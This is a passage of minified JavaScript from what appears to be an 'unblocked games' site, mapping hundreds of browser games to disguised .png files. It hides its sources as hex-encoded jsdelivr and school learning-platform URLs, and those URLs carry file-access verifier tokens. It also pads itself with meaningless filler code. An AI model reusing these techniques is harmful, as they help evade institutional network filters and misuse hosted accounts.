nt"],["322208569","GLGZrATCPo81nYJhJUTzgAgZycm30cO0ggDLDA2n"],["322208728","BAH8yN2Kg7AMP5P8Ym4UDN9uTW46bJAkBGH0iP62"],["322208914","U1BPK9DFwWBBRXSEVxfUxP60ZvZ1pbpkKutxTCU4"],["322209090","ewJWZuEKloGJDqYHxbvx2AgYt37xTKcYGvavQDpW"],["322209338","CJXxRmCYUMSjAWOyfZBHvlKiewlwDUHyO9xyyPPY"],["322209499","TZut4zFH10cK5WLoZwHkhGm8RrMFGvoejlqemQlb"],["322209579","JsbRIPmUl2Qa97Hc5r2ZtGywLJ1no63IEFvGwR4M"],["322209743","WPRiyF5sccDyeBctgMvMIDVUvn3Jb3R99J0f7pwR"],["324986367","31lVGdGGTo93GGZ3Z8IohEXJVjPp3QotqmpWW451"],["324986622","Oik0wbVi0GKB8wWcFmrPSKgxjzhGkaeGmLza0CQA"],["324986808","GTsl7CCAsLDLAHxprFKyqdspadIK97h2ZfVuvXEr"],["324986860","oLc50ze4ueoHbG9glN6SIhJ0c9Ye1vKZ8tUUgK2b"],["324987027","o6nHAS6YKcH5a7YBEjXpbNCkIRAhGKXXqqXFgrPO"],["324987077","MVvWhKxycP7RIL4XFMynhJ4FF5B0XqKcv4XioLf3"],["324987135","pMfSrN2JkGXH8MsQzMSlwsSfVWXwltnZOxXe9bJc"],["324987188","NyDEOtWK72Zhshjo6npPe69opMRdHQHEocW7py6s"],["324987255","xsK25OQV3iVr87UYFNlBhpLbAAPDGzszZZrxhqmZ"],["324987350","7mH7bshd1j3dBJvXe07CKfUlHZmcjnLYhrEJvHAG"],["324987459","zx5rBC1zhsNQsTkyi6uTpkxMzhPgXcsKMGg90LWB"],["324987561","yiF35wUDHifJwOaUgCvOsRL7qTlhHZcBxgqHidNV"],["324987655","BjgduGfW9ikEJWUgMLGTZere6ICe5Qhh8hW4s7vh"],["324987937","ggNFivk1cJEv3hDWrio4mXTeX8P2EcKo3S89sIY1"],["324988113","3xTrSbwVaiu9NVRubQxBXu4TyqHmRWQ3BvWQtujW"],["324988176","TotnIQlVvGtiwtmJEG5QLVYufOA6iswto0rDs65G"],["324988230","cZzLWIwcWqOoOuRSrI4IODHwvqBvT3tc0BPk1Bth"],["324988288","PNBPqcuKYQM1Ka3SUO3jciaWAYDMgOKeTkKJZkH2"],["324988350","fbMrjVZxe0RQcvfnqunIkzYGQ3wc5t64fPXrlxLI"],["324988670","imfUkpPGMFAQpSac2o2S7cuPKonATfJeLaDFJ5dI"],["324988796","K324ZGStwjGOPsIKRx2OdKRlAFIjYIjexKJENFcd"],["324988932","ntKQiAOP9mJgt83gPuOZSJsdnLzlgjNjTMHC9OlV"],["324989042","HLVzWcHaSIjuobAQA6xzhRFFwCQxBZSAbs5Vi1t6"],["324989138","sb8w5Ia1Lwn4J4i2ZpaMbp9lZi2Ug7hGX2SAvl3b"]]),c2=r(v);let f=2===vsn?c2.map(([P,f])=>r("68747470733A2F2F63646E2E6A7364656C6976722E6E65742F6E706D2F")+P+"/"+f):Array.from(c.entries()).map(([P,f])=>r("68747470733a2f2f63616e7661732e696e7374727563747572652e636f6d2f66696c65732f")+P+r("2f646f776e6c6f61643f646f776e6c6f61645f6672643d312676657269666965723d")+f);let covers="68747470733A2F2F63646E2E6A7364656C6976722E6E65742F6E706D2F6172742D696E2D696D67732F636F7665727376342E7A6970";const state={ready:!1,value:0,count:0,active:!0};function initialize(){const e={enabled:!0,value:1,count:0};return state.ready=!0,state.value=e.value,state.count=e.count,e}function update(e){if(!e||!state.ready)return;const t=Number(e.value)||0,a=Number(e.count)||0;state.value=t,state.count=a}function process(e){if(!e)return null;const t={value:0,count:0,active:!1};return t.value=e.value+0,t.count=e.count+0,t.active=!!e.enabled,t}function validate(e){return"object"==typeof e&&null!==e&&("number"==typeof e.value&&"number"==typeof e.count)}function calculate(e,t){let a=e;return a+=t,a*=1,a-=t,a+=0,a}function prepare(e){const t={value:e.value,count:e.count,enabled:e.enabled};return t.value=calculate(t.value,t.count),t}function resolve(e){const t=e.value;return e.count>0?t+0:t}function execute(e){if(!validate(e))return;const t=resolve(prepare(e));state.value=t}function reset(){state.value=0,state.count=0,state.active=!0}function getValue(){return state.value}function getCount(){return state.count}function create(){return{value:getValue(),count:getCount(),enabled:state.active}}function copy(e){return e?{value:e.value,count:e.count,enabled:e.enabled}:{}}function compare(e,t){return!(!e||!t)&&(e.value===t.value&&e.count===t.count)}function normalize(e){const t=copy(e);return t.value=Number(t.value)||0,t.count=Number(t.count)||0,t.enabled=Boolean(t.enabled),t}function transform(e){const t=normalize(e);return t.value=t.value+0,t.count=1*t.count,t}function handle(e){const t=transform(e);t.enabled&&execute(t)}function collect(){const e=[];for(let t=0;t<8;t++)e.push({value:t,count:t+1,enabled:!0});return e}function inspect(e){let t=0;for(const a of e)a&&(t+=a.value,t-=a.value);return t}function select(e,t){return Array.isArray(e)?t<0||t>=e.length?null:e[t]:null}function prepareList(e){return e.map(e=>({value:e.value,count:e.count,enabled:e.enabled}))}function processList(e){const t=[];for(const a of e){const e=transform(a);e&&t.push(e)}return t}function finalize(e){if(!e)return;const t=copy(e);return t.value+=0,t.count+=0,t}const initial=initialize();update(initial);const current=create(),prepared=prepare(current);handle(prepared);const list=collect(),selected=select(list,2);selected&&execute(selected);const preparedList=prepareList(list),processedList=processList(preparedList),inspected=inspect(processedList),finalData=finalize({value:inspected,count:processedList.length,enabled:!0}),first=select(processedList,0),second=select(processedList,1);first&&second&&compare(first,second);let valueA=0,valueB=0,valueC=0,valueD=0;valueA=getValue(),valueB=getCount(),valueC=calculate(valueA,valueB),valueD=calculate(valueC,0),valueD>=0&&(valueD+=0);const dataA={value:valueA,count:valueB,enabled:!0},dataB=transform(dataA),dataC=copy(dataB),dataD=normalize(dataC);if(validate(dataD)){const e=resolve(dataD);state.value=e}const values=[valueA,valueB,valueC,valueD];for(let e=0;e<values.length;e++){const t=values[e];"number"==typeof t&&(values[e]=t+0)}const output={value:state.value,count:state.count,active:state.active,ready:state.ready},copyA=copy(output),copyB=normalize(copyA),copyC=transform(copyB);compare(copyB,copyC)&&(state.active=state.active);

var siteHTML = document.documentElement.outerHTML;

var newElement = atob('PGRmLWRkZCBpZD0icnVubmluZy1uZXctdGFiIiBoaWRkZW4+PC9kZi1kZGQ+');


siteHTML = siteHTML.replace(
        /^<html[^>]*>/i,
        match => match + newElement
);


siteHTML = btoa(unescape(encodeURIComponent(siteHTML))); /* v1.5: utf-8 safe (emoji in page) */



document.getElementById("new-tab-checkbox").checked = false;
setNewTab();


const versionURL = 2;


const gv2 = {
    "1-on-1-soccer.html": "bmr8.png",
    "1-on-1-tennis.html": "a0wu.png",
    "1.12.html": "j61r.png",
	"1.12_WASM.html": "x61r.png",
    "1.5.html": "U0R1.png",
    "1.8.html": "sDc9.png",
	"1.8_WASM.html": "x62r.png",
    "10-minutes-till-dawn.html": "RusJ.png",
    "12-mini-battles.html": "KHnO.png",
    "1v1.lol.html": "HK7g.png",
    "2048-cupcakes.html": "KzM3.png",
    "2048.html": "0yoz.png",
    "3D-flight-simulator.html": "KpuY.png",
    "3d-free-kick.html": "jRd1.png",
    "8-ball-classic.html": "5S81.png",
    "9007199254740992.html": "NYkE.png",
    "agar-io-lite.html": "zOb8.png",
    "age-of-war-2.html": "kfPv.png",
    "age-of-war.html": "cxdU.png",
    "ages-of-conflict.html": "Q4Xb.png",
    "Alpha_1.2.6.html": "nqxN.png",
    "among-us.html": "a5Zs.png",
    "angry-birds-showdown.html": "yZnR.png",
    "angry-birds-space.html": "ndEN.png",
    "angry-birds.html": "22kc.png",
    "awesome-tanks-2.html": "PsD1.png",
    "awesome-tanks.html": "YKNZ.png",
    "backrooms.html": "5ngi.png",
    "bacon-may-die.html": "4BcA.png",
    "bad-ice-cream-2.html": "rjGr.png",
    "bad-ice-cream-3.html": "0W4T.png",
    "bad-ice-cream.html": "JFba.png",
    "bad-parenting.html": "OAuu.png",
    "bad-piggies.html": "Zsca.png",
    "bad-time-simulator.html": "iXW4.png",
    "baldis-basics.html": "KyD8.png",
    "bank-robbery-2.html": "eWHJ.png",
    "bank-robbery-3.html": "IAJH.png",
    "baseball-bros.html": "I591.png",
    "basket-bros.html": "MMm7.png",
    "basket-random.html": "fCun.png",
    "basketball-legends.html": "vfdD.png",
    "basketball-stars.html": "dgFU.png",
    "Beta_1.3.html": "HqaM.png",
    "big-ice-tower-tiny-square.html": "J09H.png",
    "big-neon-tower-tiny-square.html": "ct1u.png",
    "big-tower-tiny-square-2.html": "mIoU.png",
    "big-tower-tiny-square.html": "fhp8.png",
    "bit-planes.htm": "FP95.png",
    "bitlife.html": "xu7W.png",
    "blocky-snakes.html": "VY62.png",
    "bloons-TD-2.html": "e5QZ.png",
    "bloons-TD-3.html": "cupJ.png",
    "bloons-TD-4.html": "ID5n.png",
    "bloons-TD-5.html": "NUJA.png",
    "bloons-TD.html": "TKBp.png",
    "bloxorz.html": "iNwU.png",
    "blumgi-racers.html": "GLz8.png",
    "blumgi-rocket.html": "BahU.png",
    "bob-the-robber-2.html": "X7ZU.png",
    "bob-the-robber-5.html": "75WY.png",
    "bob-the-robber.html": "hHmv.png",
    "bouncy-motors.html": "4XZG.png",
    "bow-masters.html": "hx6D.png",
    "boxel-rebound.html": "11ur.png",
    "boxing-random.htm": "bFj4.png",
    "breaking-the-bank.html": "BXvJ.png",
    "bubble-shooter.html": "LOYS.png",
    "burrito-bison-launcha-libre.html": "ceI5.png",
    "candy-crush.html": "9tgY.png",
    "capybara-clicker.html": "3XU2.png",
    "car-drawing.html": "Z9o1.png",
    "car-king-arena.html": "Iy5n.png",
    "chaos-faction-2.html": "RpcR.png",
    "chess.html": "1uFp.png",
    "choppy-orc.html": "jZap.png",
    "circloO-2.html": "JHtQ.png",
    "circloO.html": "koMa.png",
    "clash-of-vikings.html": "ougE.png",
    "cleanup-io.html": "dMH2.png",
    "cluster-rush.html": "onEJ.png",
    "cookie-clicker.htm": "HhCS.png",
    "coreball.html": "6tww.png",
    "crazy-cars.html": "PxTR.png",
    "crazy-cattle-3D.html": "k1Hf.png",
    "crazy-crash-landing.html": "GREP.png",
    "crazy-motorcycle.html": "LAeE.png",
    "crossy-road.htm": "B2bG.png",
    "cut-the-rope-2.html": "MKxb.png",
    "cut-the-rope-holiday-gift.html": "ngvJ.png",
    "cut-the-rope-time-travel.html": "L6tk.png",
    "cut-the-rope.html": "2jqW.png",
    "dadish-2.html": "Tj36.png",
    "dadish-3.html": "8d9a.png",
    "dadish.html": "IzTk.png",
    "deadly-descent.html": "1Kbp.png",
    "death-chase.html": "v7iI.png",
    "death-run-3D.html": "F4m4.png",
    "demolition-derby-crash-racing.html": "QuoI.png",
    "doodle-jump.html": "bIqu.png",
    "draw-climber.html": "X1y7.png",
    "dreadhead-parkour.htm": "9il5.png",
    "drift-boss.htm": "oHNu.png",
    "drift-hunters-pro.html": "0fnt.png",
    "drive-mad.htm": "6lcK.png",
    "duck-life-2.html": "zHf2.png",
    "duck-life-3.html": "tH8F.png",
    "duck-life-4.html": "F1WB.png",
    "duck-life-5.html": "WAqd.png",
    "duck-life.html": "DJaX.png",
    "ducklings-io.html": "PivU.png",
    "eagle-ride.html": "5Gwx.png",
    "earn-to-die-2.html": "e6rZ.png",
    "earn-to-die.html": "S6bV.png",
    "eggy-car.html": "ppgO.png",
    "elastic-face.htm": "cGyK.png",
    "escape-road-2.html": "YHgb.png",
    "escape-road-3.html": "Tpuj.png",
    "escape-road.html": "M4lp.png",
    "escaping-the-prison.html": "5iHm.png",
    "eugenes-life.html": "uPUo.png",
    "evil-glitch.html": "O2fu.png",
    "fancy-pants-adventure-2.html": "Rixm.png",
    "fancy-pants-adventure.html": "m2Tw.png",
    "fireblob.html": "OkUr.png",
    "fireboy-and-watergirl-2.html": "c1Q4.png",
    "fireboy-and-watergirl-3.html": "epzN.png",
    "fireboy-and-watergirl-4.html": "L73i.png",
    "fireboy-and-watergirl.html": "ftkz.png",
    "flappy-bird.html": "RnbM.png",
    "fleeing-the-complex.html": "AJLo.png",
    "flood-runner-2.html": "a3rN.png",
    "flood-runner-3.html": "dy45.png",
    "flood-runner-4.html": "EUnG.png",
    "fnaf-2.html": "LNT8.png",
    "fnaf-3.html": "Oi5c.png",
    "fnaf-4.html": "uNjI.png",
    "fnaf-sister-location.html": "15LV.png",
    "fnaf.html": "mJtw.png",
    "football-bros.html": "4zrA.png",
    "football-legends.html": "Gf9p.png",
    "free-rider-3.html": "rlC7.png",
    "friday-night-funkin.html": "Mb9m.png",
    "fruit-ninja.html": "385R.png",
    "funny-battle-2.html": "xwrc.png",
    "funny-battle.html": "Xfwc.png",
    "funny-mad-racing.html": "wNrY.png",
    "funny-shooter-2.html": "cORR.png",
    "geometry-dash-lite.html": "SqjF.png",
    "geometry-dash.html": "Mlqz.png",
    "geometry-vibes.html": "JZZE.png",
    "get-on-top.html": "JhsO.png",
    "getaway-shootout.html": "jQ44.png",
    "gladi-hoppers.html": "9fhl.png",
    "google-baseball.html": "v9dP.png",
    "google-dino.html": "j3Ui.png",
    "granny-2.html": "c5Ey.png",
    "granny.html": "ufj7.png",
    "guess-their-answer.html": "tu9y.png",
    "hanger-2.html": "l1u1.png",
    "happy-wheels.html": "PGIb.png",
    "helix-jump.html": "oYHT.png",
    "highway-traffic.html": "XV5S.png",
    "hill-climb-racing-lite.html": "5xhR.png",
    "hole-io.html": "Iz5d.png",
    "house-of-hazards.html": "d9VH.png",
    "hover-racer-drive.html": "IM7E.png",
    "ice-dodo.html": "6PXU.png",
    "idle-breakout.html": "pltq.png",
    "idle-dice.html": "fC8o.png",
    "Indev.html": "EiWP.png",
    "infiltrating-the-airship.html": "vgqZ.png",
    "iron-snout.html": "1u3m.png",
    "jacksmith.html": "8hvC.png",
    "jetpack-joyride.html": "iFPU.png",
    "johnny-trigger.html": "CdFg.png",
    "jumping-shell.html": "lzP5.png",
    "karate-bros.html": "o6w9.png",
    "kart-bros.html": "5CZn.png",
    "kittytoy.html": "SY3Q.png",
    "learn-to-fly-2.html": "lTQ4.png",
    "learn-to-fly-3.html": "WkMf.png",
    "learn-to-fly-idle.html": "EgPo.png",
    "learn-to-fly.html": "buMS.png",
    "level-devil.html": "omPC.png",
    "little-alchemy-2.html": "TwvM.png",
    "madalin-stunt-cars-2.html": "htsa.png",
    "madness-project-nexus.html": "3AkQ.png",
    "melon-playground.html": "9noD.png",
    "merge-round-racers.html": "8M1U.png",
    "minesweeper.html": "OLUa.png",
    "monkey-mart.htm": "uCGK.png",
    "monster-tracks.html": "ecl2.png",
    "motherload.html": "5Phy.png",
    "moto-x3m-2.html": "xPGM.png",
    "moto-x3m-3.html": "p2WB.png",
    "moto-x3m-pool-party.html": "XjCw.png",
    "moto-x3m-spooky-land.html": "dxVg.png",
    "moto-x3m-winter.html": "rFqJ.png",
    "moto-x3m.htm": "LXoU.png",
    "murder.html": "TbOj.png",
    "noob-miner.html": "FphU.png",
    "openTTD.html": "ljJP.png",
    "opposite-day.html": "XPfz.png",
    "ovo-2.html": "d3Z6.png",
    "ovo-3-dimensions.html": "R6TH.png",
    "ovo.html": "G65R.png",
    "pac-man.html": "bjrZ.png",
    "papas-bakeria.html": "IEXA.png",
    "papas-burgeria.html": "u5Re.png",
    "papas-cheeseria.html": "CFgC.png",
    "papas-cupcakeria.html": "ec2v.png",
    "papas-donuteria.html": "Gsqp.png",
    "papas-freezeria.html": "tFdO.png",
    "papas-hot-doggeria.html": "3h1f.png",
    "papas-pancakeria.html": "K7SA.png",
    "papas-pastaria.html": "uNWq.png",
    "papas-pizzeria.html": "4IG7.png",
    "papas-scooperia.html": "uZ8o.png",
    "papas-sushiria.html": "w0kT.png",
    "papas-taco-mia.html": "2wz6.png",
    "papas-wingeria.html": "owPG.png",
    "paper-io-2.htm": "Bfro.png",
    "parking-fury-2.html": "GZQZ.png",
    "parking-fury-3.html": "fTzE.png",
    "parking-fury.html": "M1hH.png",
    "picos-school.html": "HWnQ.png",
    "ping-pong-chaos.html": "DS4E.png",
    "pixel-speedrun.html": "SHn3.png",
    "plants-vs-zombies.html": "NbA9.png",
    "plonky.html": "b61k.png",
    "polytrack.html": "DE9F.png",
    "poor-bunny.html": "xaID.png",
    "pou.html": "X8R2.png",
    "ragdoll-archers.htm": "kWNk.png",
    "ragdoll-hit.html": "EWWn.png",
    "ragdoll-soccer.html": "gWkN.png",
    "red-ball-4-vol-1.html": "GRUz.png",
    "red-ball-4-vol-2.html": "hBn6.png",
    "red-ball-4-vol-3.html": "bch3.png",
    "retro-bowl-college.html": "aInO.png",
    "retro-bowl.html": "Yy0M.png",
    "retro-highway.html": "qFsj.png",
    "retro-ping-pong.html": "D164.png",
    "riddle-school-2.html": "yJdQ.png",
    "riddle-school-3.html": "43bI.png",
    "riddle-school-4.html": "vRLt.png",
    "riddle-school-5.html": "Z6Xd.png",
    "riddle-school.html": "naCJ.png",
    "riddle-transfer-2.html": "q1re.png",
    "riddle-transfer.html": "ddCf.png",
    "rocket-soccer-derby.html": "A6JU.png",
    "rooftop-run.html": "3zaw.png",
    "rooftop-snipers-2.html": "i5c6.png",
    "rooftop-snipers.htm": "ZZNJ.png",
    "run-2.html": "LnUI.png",
    "run-3.html": "JvYe.png",
    "run.html": "kIKt.png",
    "sand-game.html": "xe3U.png",
    "sandbox-city.html": "sUCT.png",
    "short-life.html": "9fjo.png",
    "six-cats-under.html": "c4IT.png",
    "slope-2-player.html": "8DH4.png",
    "slope-3.html": "Jsgx.png",
    "slope.html": "MJ7v.png",
    "slow-roads.html": "PucL.png",
    "sm-63.html": "F7Y0.png",
    "sm-64.html": "kFMn.png",
    "snail-bob-2.html": "EEYC.png",
    "snail-bob-3.html": "QJV4.png",
    "snail-bob-4.html": "XZWI.png",
    "snail-bob-5.html": "LLe5.png",
    "snail-bob-6.html": "cHnx.png",
    "snail-bob-7.html": "n7wj.png",
    "snail-bob-8.html": "6XL8.png",
    "snail-bob.html": "1Pu7.png",
    "snow-rider.htm": "uo2o.png",
    "snow-road.htm": "3G4F.png",
    "snowball-io.html": "mvEO.png",
    "soccer-bros.html": "iRLB.png",
    "soccer-random.htm": "1hPx.png",
    "space-is-key-2.html": "sJpn.png",
    "space-is-key.html": "1IGu.png",
    "space-waves.html": "vgty.png",
    "spacebar-clicker.html": "EXCK.png",
    "speed-stars.html": "0UdT.png",
    "sprunki.html": "MGdi.png",
    "stack.html": "ro1p.png",
    "stacktris.html": "CpvQ.png",
    "state-io.html": "j69j.png",
    "stealing-the-diamond.html": "z91V.png",
    "stick-archers-battle.html": "PBM3.png",
    "stick-fighter.html": "ZLkf.png",
    "stick-merge.html": "ufku.png",
    "stickman-hook.html": "sqGn.png",
    "subway-surfers-beijing.html": "YehW.png",
    "subway-surfers-havana.html": "T3Sz.png",
    "subway-surfers-san-francisco.html": "0Dh4.png",
    "super-bike-the-champion.html": "IF7X.png",
    "super-liquid-soccer.html": "TmeW.png",
    "super-star-car.html": "T6Jy.png",
    "superhot.html": "jsBq.png",
    "table-tennis-world-tour.html": "Rm8s.png",
    "tag.html": "iJZV.png",
    "tanuki-sunset.html": "g9Ni.png",
    "tap-road.html": "LTkJ.png",
    "temple-of-boom.html": "kYQO.png",
    "temple-run-2.htm": "RUSQ.png",
    "territorial-io.html": "mCQ1.png",
    "tetrominoes.html": "6oY4.png",
    "the-impossible-quiz-2.html": "3VlV.png",
    "the-impossible-quiz.html": "kpcJ.png",
    "there-is-no-g.html": "hEbO.png",
    "they-are-coming.html": "zyAj.png",
    "this-is-the-only-level-too.html": "x8RZ.png",
    "this-is-the-only-level.html": "nLnP.png",
    "time-shooter-2.html": "8r2o.png",
    "time-shooter-3.htm": "tOKn.png",
    "tiny-fishing.html": "vE0B.png",
    "tomb-of-the-mask.htm": "DAVX.png",
    "trap-the-cat.html": "KBu9.png",
    "trivia-crack.html": "meF4.png",
    "tube-jumpers.html": "RX1C.png",
    "tunnel-rush.html": "xeby.png",
    "unicycle-hero.html": "oJRu.png",
    "vex-4.html": "3yQR.png",
    "vex-5.html": "QRAJ.png",
    "vex-6.htm": "TE1w.png",
    "vex-7.htm": "T6bg.png",
    "vex-8.htm": "eLAP.png",
    "vex-x3m-2.html": "RpKl.png",
    "vex-x3m.html": "9BvI.png",
    "volley-random.html": "5m19.png",
    "war-the-knights.html": "cP37.png",
    "we-become-what-we-behold.html": "Ic2c.png",
    "wheelie-bike.html": "V9qq.png",
    "wheely-2.html": "vfDJ.png",
    "wheely-3.html": "6dz3.png",
    "wheely-4.html": "KkRj.png",
    "wheely-5.html": "CqtC.png",
    "wheely-6.html": "yLoK.png",
    "wheely-7.html": "5WXf.png",
    "wheely-8.html": "aVul.png",
    "wheely.html": "2kXu.png",
    "wordle-unlimited.html": "sKjJ.png",
    "worlds-hardest-game-2.html": "Xuab.png",
    "worlds-hardest-game-3.html": "WCuf.png",
    "worlds-hardest-game.html": "m5vB.png",
    "wrestle-bros.html": "1S8S.png",
    "yohoho-io.html": "syJm.png",
    "zombie-rush.html": "v9Iw.png",
    "zrist.html": "PD0o.png"
};

const urlsv2 = ["https://cdn.jsdelivr.net/npm/smart-tomato-tree/Mb9m.png", "https://cdn.jsdelivr.net/npm/lemonstudywork/sUCT.png", "https://cdn.jsdelivr.net/npm/lemonstudywork2/c5Ey.png", "https://cdn.jsdelivr.net/npm/lemonstudywork2/OAuu.png", "https://cdn.jsdelivr.net/npm/trumpet-and-lights/SqjF.png", "https://cdn.jsdelivr.net/npm/trumpet-and-lights/T6Jy.png", "https://cdn.jsdelivr.net/npm/nights-many-dark/ufj7.png", "https://cdn.jsdelivr.net/npm/nights-many-dark/wNrY.png", "https://cdn.jsdelivr.net/npm/runninghiking/15LV.png", "https://cdn.jsdelivr.net/npm/runninghiking/htsa.png", "https://cdn.jsdelivr.net/npm/runninghiking2/0fnt.png", "https://cdn.jsdelivr.net/npm/runninghiking2/k1Hf.png", "https://cdn.jsdelivr.net/npm/sea-creature-sponge/AJLo.png", "https://cdn.jsdelivr.net/npm/sea-creature-sponge/IF7X.png", "https://cdn.jsdelivr.net/npm/sea-creature-sponge2/KpuY.png", "https://cdn.jsdelivr.net/npm/sea-creature-sponge2/KyD8.png", "https://cdn.jsdelivr.net/npm/sea-creature-sponge2/cORR.png", "https://cdn.jsdelivr.net/npm/cookies-donuts-ok/IAJH.png", "https://cdn.jsdelivr.net/npm/cookies-donuts-ok/Tpuj.png", "https://cdn.jsdelivr.net/npm/cookies-donuts-ok/vgqZ.png", "https://cdn.jsdelivr.net/npm/cookies-donuts-ok2/9fhl.png", "https://cdn.jsdelivr.net/npm/cookies-donuts-ok2/LTkJ.png", "https://cdn.jsdelivr.net/npm/cookies-donuts-ok2/eWHJ.png", "https://cdn.jsdelivr.net/npm/backpack-blue-sky/HK7g.png", "https://cdn.jsdelivr.net/npm/backpack-blue-sky/XV5S.png", "https://cdn.jsdelivr.net/npm/backpack-blue-sky/ceI5.png", "https://cdn.jsdelivr.net/npm/superoceanlava/A6JU.png", "https://cdn.jsdelivr.net/npm/superoceanlava/g9Ni.png", "https://cdn.jsdelivr.net/npm/superoceanlava/uPUo.png", "https://cdn.jsdelivr.net/npm/superoceanwater/Jsgx.png", "https://cdn.jsdelivr.net/npm/superoceanwater/M4lp.png", "https://cdn.jsdelivr.net/npm/superoceanwater/R6TH.png", "https://cdn.jsdelivr.net/npm/superoceanwater/YehW.png", "https://cdn.jsdelivr.net/npm/bananagenius/4XZG.png", "https://cdn.jsdelivr.net/npm/bananagenius/GREP.png", "https://cdn.jsdelivr.net/npm/bananagenius/RusJ.png", "https://cdn.jsdelivr.net/npm/bananagenius/v7iI.png", "https://cdn.jsdelivr.net/npm/umbrella-rain-wind/0Dh4.png", "https://cdn.jsdelivr.net/npm/umbrella-rain-wind/T3Sz.png", "https://cdn.jsdelivr.net/npm/umbrella-rain-wind/uZ8o.png", "https://cdn.jsdelivr.net/npm/umbrella-rain-snow/5CZn.png", "https://cdn.jsdelivr.net/npm/umbrella-rain-snow/L6tk.png", "https://cdn.jsdelivr.net/npm/umbrella-rain-snow/YHgb.png", "https://cdn.jsdelivr.net/npm/umbrella-rain-snow/cP37.png", "https://cdn.jsdelivr.net/npm/rainwind-snow/3zaw.png", "https://cdn.jsdelivr.net/npm/rainwind-snow/q1re.png", "https://cdn.jsdelivr.net/npm/rainwind-snow/QuoI.png", "https://cdn.jsdelivr.net/npm/rainwind-snow/WkMf.png", "https://cdn.jsdelivr.net/npm/telephone-water/hx6D.png", "https://cdn.jsdelivr.net/npm/telephone-water/MKxb.png", "https://cdn.jsdelivr.net/npm/telephone-water/TwvM.png", "https://cdn.jsdelivr.net/npm/telephone-water/zyAj.png", "https://cdn.jsdelivr.net/npm/build-create-energy/1Kbp.png", "https://cdn.jsdelivr.net/npm/build-create-energy/2jqW.png", "https://cdn.jsdelivr.net/npm/build-create-energy/LNT8.png", "https://cdn.jsdelivr.net/npm/build-create-energy/jsBq.png", "https://cdn.jsdelivr.net/npm/rock-stone-glass/5WXf.png", "https://cdn.jsdelivr.net/npm/rock-stone-glass/JZZE.png", "https://cdn.jsdelivr.net/npm/rock-stone-glass/Oi5c.png", "https://cdn.jsdelivr.net/npm/rock-stone-glass/yZnR.png", "https://cdn.jsdelivr.net/npm/rock-stone-glass2/3AkQ.png", "https://cdn.jsdelivr.net/npm/rock-stone-glass2/ddCf.png", "https://cdn.jsdelivr.net/npm/rock-stone-glass2/F7Y0.png", "https://cdn.jsdelivr.net/npm/rock-stone-glass2/w0kT.png", "https://cdn.jsdelivr.net/npm/rock-stone-glass2/xu7W.png", "https://cdn.jsdelivr.net/npm/lemon-building/5ngi.png", "https://cdn.jsdelivr.net/npm/lemon-building/DAVX.png", "https://cdn.jsdelivr.net/npm/lemon-building/IEXA.png", "https://cdn.jsdelivr.net/npm/lemon-building/Z6Xd.png", "https://cdn.jsdelivr.net/npm/lemon-building/z91V.png", "https://cdn.jsdelivr.net/npm/grass-and-football/9fjo.png", "https://cdn.jsdelivr.net/npm/grass-and-football/CqtC.png", "https://cdn.jsdelivr.net/npm/grass-and-football/IM7E.png", "https://cdn.jsdelivr.net/npm/grass-and-football/KkRj.png", "https://cdn.jsdelivr.net/npm/grass-and-football/RpcR.png", "https://cdn.jsdelivr.net/npm/light-bulb-socks/3G4F.png", "https://cdn.jsdelivr.net/npm/light-bulb-socks/CFgC.png", "https://cdn.jsdelivr.net/npm/light-bulb-socks/Iz5d.png", "https://cdn.jsdelivr.net/npm/light-bulb-socks/j61r.png", "https://cdn.jsdelivr.net/npm/light-bulb-socks2/6XL8.png", "https://cdn.jsdelivr.net/npm/light-bulb-socks2/Gsqp.png", "https://cdn.jsdelivr.net/npm/light-bulb-socks2/gWkN.png", "https://cdn.jsdelivr.net/npm/light-bulb-socks2/kfPv.png", "https://cdn.jsdelivr.net/npm/light-bulb-socks2/mvEO.png", "https://cdn.jsdelivr.net/npm/light-bulb-socks2/yLoK.png", "https://cdn.jsdelivr.net/npm/mountain-skateboard/9noD.png", "https://cdn.jsdelivr.net/npm/mountain-skateboard/NUJA.png", "https://cdn.jsdelivr.net/npm/mountain-skateboard/c4IT.png", "https://cdn.jsdelivr.net/npm/mountain-skateboard/mJtw.png", "https://cdn.jsdelivr.net/npm/mountain-skateboard/ndEN.png", "https://cdn.jsdelivr.net/npm/mountain-skateboard/uNWq.png", "https://cdn.jsdelivr.net/npm/phone-mice-tv/0UdT.png", "https://cdn.jsdelivr.net/npm/phone-mice-tv/iFPU.png", "https://cdn.jsdelivr.net/npm/phone-mice-tv/LLe5.png", "https://cdn.jsdelivr.net/npm/phone-mice-tv/NbA9.png", "https://cdn.jsdelivr.net/npm/phone-mice-tv/uNjI.png", "https://cdn.jsdelivr.net/npm/keyboard-mouse-screen/3VlV.png", "https://cdn.jsdelivr.net/npm/keyboard-mouse-screen/5iHm.png", "https://cdn.jsdelivr.net/npm/keyboard-mouse-screen/6dz3.png", "https://cdn.jsdelivr.net/npm/keyboard-mouse-screen/cHnx.png", "https://cdn.jsdelivr.net/npm/keyboard-mouse-screen/EWWn.png", "https://cdn.jsdelivr.net/npm/keyboard-mouse-screen/uo2o.png", "https://cdn.jsdelivr.net/npm/keyboard-mouse-screen/Z9o1.png", "https://cdn.jsdelivr.net/npm/moon-skies-stars/dMH2.png", "https://cdn.jsdelivr.net/npm/moon-skies-stars/ec2v.png", "https://cdn.jsdelivr.net/npm/moon-skies-stars/GRUz.png", "https://cdn.jsdelivr.net/npm/moon-skies-stars/hHmv.png", "https://cdn.jsdelivr.net/npm/moon-skies-stars/I591.png", "https://cdn.jsdelivr.net/npm/moon-skies-stars/Rixm.png", "https://cdn.jsdelivr.net/npm/moon-skies-stars/sDc9.png", "https://cdn.jsdelivr.net/npm/moon-skies-galaxy/3h1f.png", "https://cdn.jsdelivr.net/npm/moon-skies-galaxy/F1WB.png", "https://cdn.jsdelivr.net/npm/moon-skies-galaxy/Iy5n.png", "https://cdn.jsdelivr.net/npm/moon-skies-galaxy/LAeE.png", "https://cdn.jsdelivr.net/npm/moon-skies-galaxy/n7wj.png", "https://cdn.jsdelivr.net/npm/moon-skies-galaxy/TbOj.png", "https://cdn.jsdelivr.net/npm/moon-skies-galaxy/vfDJ.png", "https://cdn.jsdelivr.net/npm/potato-spaceship/JvYe.png", "https://cdn.jsdelivr.net/npm/potato-spaceship/MGdi.png", "https://cdn.jsdelivr.net/npm/potato-spaceship/PucL.png", "https://cdn.jsdelivr.net/npm/potato-spaceship/QJV4.png", "https://cdn.jsdelivr.net/npm/potato-spaceship/d9VH.png", "https://cdn.jsdelivr.net/npm/potato-spaceship/kpcJ.png", "https://cdn.jsdelivr.net/npm/potato-spaceship/owPG.png", 